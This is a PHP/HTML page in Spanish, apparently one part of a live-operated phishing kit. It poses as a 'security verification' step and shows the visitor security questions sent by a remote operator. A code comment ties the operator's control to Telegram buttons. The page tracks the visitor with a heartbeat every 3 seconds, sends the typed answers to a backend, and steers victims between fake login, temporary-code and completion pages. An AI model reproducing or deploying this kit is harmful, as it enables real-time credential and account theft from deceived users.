<?php
session_start();
require_once __DIR__ . '/config.php';

$sid = limpiarId($_GET['sid'] ?? ($_SESSION['user_sid'] ?? ''));
if ($sid !== '') {
    $_SESSION['user_sid'] = $sid;
}

$sesiones = cargarSesiones();
if (!is_array($sesiones)) {
    $sesiones = [];
}

$s = ($sid !== '' && isset($sesiones[$sid]) && is_array($sesiones[$sid])) ? $sesiones[$sid] : [];
$p1 = trim((string)($s['p1'] ?? ''));
$p2 = trim((string)($s['p2'] ?? ''));
$mostrarError = (isset($_GET['err']) && $_GET['err'] === '1') || (!empty($s['error']) && ($s['destino'] ?? '') === 'preguntas_error');
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Preguntas de Verificación</title>
    <style>
        body { font-family: Arial, sans-serif; display: flex; justify-content: center; align-items: center; min-height: 100vh; margin: 0; background: #f4f6f9; padding: 16px; box-sizing: border-box; }
        .card { background: #fff; padding: 30px; border-radius: 10px; box-shadow: 0 4px 16px rgba(0,0,0,.08); max-width: 420px; width: 100%; box-sizing: border-box; }
        h3 { margin-top: 0; color: #1f2937; }
        label { display: block; font-weight: bold; margin-bottom: 6px; color: #111827; }
        input { width: 100%; padding: 10px; margin-bottom: 16px; border: 1px solid #ccc; border-radius: 6px; box-sizing: border-box; font-size: 15px; }
        button { width: 100%; padding: 12px; background: #0d6efd; color: #fff; border: none; border-radius: 6px; cursor: pointer; font-size: 15px; font-weight: bold; }
        button:disabled { background: #93c5fd; cursor: not-allowed; }
        .err { background: #f8d7da; color: #842029; border: 1px solid #f5c2c7; padding: 10px 12px; border-radius: 6px; margin-bottom: 14px; font-size: 14px; }
        .esperando { text-align: center; color: #6b7280; font-size: 14px; padding: 12px 0; }
    </style>
</head>
<body>
    <div class="card">
        <h3>Verificación de Seguridad</h3>

        <div id="errBox" class="err" style="display: <?php echo $mostrarError ? 'block' : 'none'; ?>;">
            La información ingresada es errónea. Verifique e intente nuevamente.
        </div>

        <div id="esperandoBox" class="esperando" style="display: <?php echo ($p1 === '' || $p2 === '') ? 'block' : 'none'; ?>;">
            Cargando preguntas de seguridad...
        </div>

        <form id="formPreg" style="display: <?php echo ($p1 !== '' && $p2 !== '') ? 'block' : 'none'; ?>;">
            <label id="lblP1" for="r1"><?php echo htmlspecialchars($p1, ENT_QUOTES, 'UTF-8'); ?></label>
            <input type="text" id="r1" name="r1" required placeholder="Escriba su respuesta...">

            <label id="lblP2" for="r2"><?php echo htmlspecialchars($p2, ENT_QUOTES, 'UTF-8'); ?></label>
            <input type="text" id="r2" name="r2" required placeholder="Escriba su respuesta...">

            <button type="submit" id="btnEnviar">Enviar</button>
        </form>
    </div>

    <script>
        const sid = <?php echo json_encode($sid); ?>;
        const rutas = {
            'login': 'index.php',
            'login_error': 'index.php?err=1',
            'temporal': 'temporal.php',
            'temporal_error': 'temporal.php?err=1',
            'finalizado': 'finalizado.php'
        };

        if (sid) {
            function enviarLatido() {
                fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, {
                    method: 'POST',
                    keepalive: true
                }).catch(() => {});
            }

            enviarLatido();
            setInterval(enviarLatido, 3000);
            window.addEventListener('pagehide', enviarLatido);

            // Actualiza las preguntas en vivo o redirige si pulsas otro botón en Telegram
            setInterval(() => {
                fetch(`api.php?action=estado&sid=${encodeURIComponent(sid)}&_=${Date.now()}`)
                    .then(r => r.json())
                    .then(data => {
                        if (data.destino && rutas[data.destino]) {
                            const base = rutas[data.destino];
                            const sep = base.includes('?') ? '&' : '?';
                            window.location.href = `${base}${sep}sid=${encodeURIComponent(sid)}`;
                            return;
                        }

                        if (data.destino === 'preguntas_error' || data.error === true) {
                            document.getElementById('errBox').style.display = 'block';
                        } else {
                            document.getElementById('errBox').style.display = 'none';
                        }

                        const p1 = (data.p1 || '').trim();
                        const p2 = (data.p2 || '').trim();

                        if (p1 !== '' && p2 !== '') {
                            document.getElementById('lblP1').textContent = p1;
                            document.getElementById('lblP2').textContent = p2;
                            document.getElementById('esperandoBox').style.display = 'none';
                            document.getElementById('formPreg').style.display = 'block';
                        }
                    })
                    .catch(() => {});
            }, 2000);
        }

        document.getElementById('formPreg').addEventListener('submit', function(e) {
            e.preventDefault();
            const btn = document.getElementById('btnEnviar');
            btn.disabled = true;

            fetch('api.php?action=responder_preguntas', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    sid: sid,
                    r1: document.getElementById('r1').value,
                    r2: document.getElementById('r2').value
                })
            })
            .then(r => r.json())
            .then(res => {
                if (res.status === 'ok') {
                    window.location.href = `carga.php?sid=${encodeURIComponent(sid)}`;
                } else {
                    btn.disabled = false;
                }
            })
            .catch(() => {
                btn.disabled = false;
            });
        });
    </script>
</body>
</html>
